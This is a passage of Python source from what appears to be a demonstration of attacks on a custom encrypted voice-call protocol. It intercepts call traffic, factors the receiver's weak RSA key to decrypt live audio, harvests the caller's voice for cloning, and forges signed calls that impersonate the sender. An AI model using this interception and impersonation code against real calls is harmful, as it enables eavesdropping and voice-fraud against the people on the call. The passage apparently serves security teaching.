        self._drained = 0                         # how many _pcm frames the re-voice driver has read
        self._voice_buf = b""                     # decrypted audio awaiting a flush into the voice profile
        self.sender_name = ""
        self.sender_src = ""                      # the sender's IP, seen on the call frames (for B2)
        self.epoch = 0
        self.seen = 0                             # audio frames observed on the channel
        self.decoded = 0                          # audio frames actually decrypted (after the break)

    @property
    def live(self) -> bool:
        return bool(self._wrapped)

    @property
    def broken(self) -> bool:
        return self._receiver_priv is not None

    def start(self) -> None:
        # Ride the MITM's existing sniff channel (BroadcastListener on port 7000), demuxed by frame
        # magic - so the MITM intercepts the live call wherever it already sniffs messages (broadcast,
        # or ARP-spoof inject), with no separate port/socket.
        self.chan.listener.on_datagram = self._on_datagram

    def stop(self) -> None:
        if self.chan.listener.on_datagram == self._on_datagram:   # == not is: bound methods aren't identical
            self.chan.listener.on_datagram = None
        try:
            self.player.stop()
        except Exception:
            pass

    def _on_datagram(self, data: bytes, src) -> None:
        parsed = live_call.parse_voice(data)
        if parsed is not None and src:
            self.sender_src = src[0]              # remember the caller's IP (to factor its key in B2)
        if parsed is None:
            return
        ftype, epoch, seq, body = parsed
        if ftype == live_call.TYPE_REKEY:
            self._on_rekey(epoch, body)
        elif ftype == live_call.TYPE_AUDIO:
            self._on_audio(epoch, seq, body)

    def _on_rekey(self, epoch: int, body: bytes) -> None:
        try:
            wrapped, _sig, name = live_call.parse_rekey_body(body)
        except ValueError:
            return
        name_safe = safe_name(name)
        new_call = (self.epoch and epoch < self.epoch) or (self.sender_name and name_safe != self.sender_name)
        first = epoch not in self._wrapped
        self._wrapped[epoch] = wrapped
        self.sender_name, self.epoch = name_safe, epoch
        if new_call:
            self.player.reset()           # new call restarts seq at 0; re-anchor or its audio won't play
            self._voice_buf = b""         # don't fold a previous call's tail into the new voice batch
        if self.broken:                           # already factored: unwrap this new epoch at once
            self._unwrap(epoch, wrapped)
        elif first:
            self.chan.log(f"LIVE call rekey from '{name}' (epoch {epoch}) captured - Factor the "
                          f"receiver's RSA to listen in.", "step")

    def _on_audio(self, epoch: int, seq: int, frame: bytes) -> None:
        self.seen += 1
        if len(self._cipher) < 262144:            # keep up to 256 KB of raw ciphertext to prove it is
            self._cipher += frame                 # encrypted (works even before/without factoring)
        keys = self._keys.get(epoch)
        if keys is None:
            return                                # locked: not factored, or this epoch's rekey missed
        try:
            pcm = cl.decrypt_frame(keys[0], keys[1], keys[2], epoch, seq, frame)
        except ValueError:
            return
        self.decoded += 1
        self._pcm.append(pcm)
        self._harvest_voice(pcm)             # bank the sender's voice while we listen, for the forge
        self.player.push(seq, pcm)

    def _harvest_voice(self, pcm: bytes) -> None:
        """Fold freshly decrypted call audio into the sender's rolling voice profile, and keep a saved
        copy of the intercepted voice on disk. Done here (not only while forging) so the MITM banks the
        sender's voice just by LISTENING - then the forge can speak in that voice even when the real
        sender has gone silent. Flushed in ~2 s batches to keep the 30 ms frame path cheap."""
        self._voice_buf += pcm
        if len(self._voice_buf) < int(VOICE_FLUSH_SECONDS * audio_io.CALL_RATE) * 2:
            return
        batch, self._voice_buf = self._voice_buf, b""
        try:
            self.chan.add_voice_reference(self.sender_name, audio_io.pcm_to_wav(batch, audio_io.CALL_RATE))
            if not self.chan.forging():      # a forge drains _pcm; keep the full copy saved while listening
                self.chan.save_voice_profile(self.sender_name, b"".join(self._pcm))
        except Exception:
            pass

    def _unwrap(self, epoch: int, wrapped: bytes) -> None:
        try:
            des, aes = cl.unwrap_keys(self._receiver_priv, wrapped)
            self._keys[epoch] = (des, aes, cl.derive_mac_key(des, aes))
        except ValueError:
            pass

    def break_call(self) -> str:
        """Factor the receiver's 256-bit RSA (yafu) and unwrap every captured epoch's session keys;
        after this, audio decrypts live. Needs the receiver's IP set on the channel."""
        if not self._wrapped:
            raise RuntimeError("no live call captured yet - wait for a rekey on the call channel")
        pub = self.chan._fetch_receiver_pubkey()
        self.chan.log(f"Factoring the receiver's RSA-256 ({int(pub.n).bit_length()}-bit) to read the "
                      f"live call (yafu) ...", "step")
        self._receiver_priv = self.chan._factor_private(pub)
        for epoch, wrapped in list(self._wrapped.items()):
            self._unwrap(epoch, wrapped)
        if self.autoplay:
            try:
                self.player.start()
            except Exception as exc:              # no audio device (headless): decode-only still works
                self.chan.log(f"Live-call playback unavailable ({exc}); decoding only.", "warn")
        self.chan.log(f"FACTORED the receiver's key - the 'private' live call from "
                      f"'{self.sender_name}' is now wide open and playing.", "bad")
        return self.sender_name

    def cipher_sample(self) -> bytes:
        """A sample of the raw encrypted frame bytes as captured on the wire - to show (Listen / byte
        stats) that the live call is only ciphertext to the MITM until it factors the receiver's key."""
        return bytes(self._cipher)

    def drain_pcm(self) -> bytes:
        """Return decrypted audio captured since the last call (for the B2 re-voice driver) and FREE
        it, so the buffer stays bounded over a long forged call. Only the forge driver drains; passive
        listening never does, so `save_wav`'s full-call capture is unaffected."""
        new = self._pcm[self._drained:]
        self._pcm = []
        self._drained = 0
        return b"".join(new)

    def save_wav(self, path) -> int:
        """Write the decrypted audio captured so far as a WAV. Returns the number of frames saved."""
        with open(path, "wb") as f:
            f.write(audio_io.pcm_to_wav(b"".join(self._pcm), audio_io.CALL_RATE))
        return len(self._pcm)

    def status(self) -> dict:
        return {"live": self.live, "broken": self.broken, "sender": self.sender_name,
                "epoch": self.epoch, "seen": self.seen, "decoded": self.decoded}


class CallForger:
    """Streams a forged live call AS the sender (3.2 Phase B2): periodic rekeys signed with the
    sender's FACTORED private key - so the receiver verifies them against the pinned key and accepts
    the call as genuine (VERIFIED) - plus CTR-encrypted frames. Audio is fed in via stream_clip by the
    re-voice driver, not captured from a mic. Mirrors live_call.CallSender, but the keys come from
    factoring and the audio is supplied."""

    def __init__(self, sender_name: str, sender_priv, receiver_pub, receiver_ip: str = "",
                 broadcast_addr: str = "255.255.255.255", log=None):
        self.sender_name = safe_name(sender_name)
        self.sender_priv = sender_priv
        self.receiver_pub = receiver_pub
        self.log = log or (lambda m, lvl="info": None)
        self._unicast = [receiver_ip] if receiver_ip else []
        self._sender = net.DatagramSender(net.CALL_PORT, broadcast_addr)
        self._lock = threading.Lock()
        self._stop = threading.Event()
        self._timer = None
        self.epoch = 0
        self.seq = 0
        self._keys = None
        self.clips = 0

    def start(self) -> None:
        self._roll_epoch()                       # first signed rekey before any audio
        self._timer = threading.Thread(target=self._rekey_loop, daemon=True)
        self._timer.start()

    def stop(self) -> None:
        self._stop.set()
        self._sender.close()

    def _roll_epoch(self) -> None:
        des, aes = cl.new_session_keys()
        mac = cl.derive_mac_key(des, aes)
        epoch = self.epoch + 1
        wrapped, sig = cl.seal_rekey(self.receiver_pub, self.sender_priv, des, aes, epoch)
        body = live_call.pack_rekey_body(wrapped, sig, self.sender_name)
        self._sender.send(live_call.pack_voice(live_call.TYPE_REKEY, epoch, 0, body),
                          unicast=self._unicast)
        with self._lock:
            self.epoch, self._keys = epoch, (des, aes, mac)

    def _rekey_loop(self) -> None:
        while not self._stop.wait(live_call.REKEY_SECONDS):
            try:
                self._roll_epoch()
            except Exception as exc:
                self.log(f"Forge rekey failed: {exc}", "warn")

    def stream_clip(self, wav: bytes) -> None:
        """Frame a cloned WAV (any rate) and stream it as the current epoch's audio, paced at the frame
        rate so it plays at natural speed on the receiver."""
        arr, _rate = audio_io.wav_to_array(audio_io.concat_wavs([wav], audio_io.CALL_RATE))
        pcm = arr.reshape(-1).tobytes()
        fb = audio_io.FRAME_BYTES
        for i in range(0, len(pcm) - fb + 1, fb):
            if self._stop.is_set():
                return
            with self._lock:
                if self._keys is None:
                    return
                des, aes, mac = self._keys
                epoch, seq = self.epoch, self.seq
                self.seq += 1
            enc = cl.encrypt_frame(des, aes, mac, epoch, seq, pcm[i:i + fb])
            self._sender.send(live_call.pack_voice(live_call.TYPE_AUDIO, epoch, seq, enc),
                              unicast=self._unicast)
            time.sleep(audio_io.FRAME_MS / 1000.0)
        self.clips += 1
